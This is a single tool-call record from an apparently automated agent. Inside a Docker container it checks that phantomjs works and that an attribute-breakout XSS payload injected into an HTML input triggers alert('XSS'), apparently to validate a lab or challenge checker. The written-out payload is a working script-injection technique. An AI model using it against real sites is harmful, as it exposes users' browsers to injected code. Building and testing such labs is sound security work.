# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"验证 phantomjs 在 phantom 平台下可用，并验证逃逸 payload 能触发 alert('XSS')","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cid=463ff16c2bb1; echo '--- container qt env ---'; docker exec $cid env | grep -i -E 'QT_|DISPLAY' ; echo '--- phantomjs default platform ---'; docker exec $cid sh -c 'timeout 10 phantomjs --version' 2\u003e\u00261 | tail -3; echo '--- phantomjs phantom platform ---'; docker exec -e QT_QPA_PLATFORM=phantom $cid sh -c 'timeout 10 phantomjs --version' 2\u003e\u00261 | tail -3; echo '--- xss page check with phantom platform ---'; docker exec -e QT_QPA_PLATFORM=phantom $cid sh -c 'cd /python-docker; printf \"%s\" \"\u003chtml\u003e\u003cbody\u003e\u003cinput type=text name=solution value=\\\"\\\"\u003e\u003cscript\u003ealert(\\\"XSS\\\")\u003c/script\u003e\\\"\u003e\u003c/body\u003e\u003c/html\u003e\" \u003e /tmp/t.html; echo file:///tmp/t.html | timeout 8 phantomjs check.js' 2\u003e\u00261 | tail -6","timeout":90},"identifier":"verify_phantomjs_and_payload"}
```

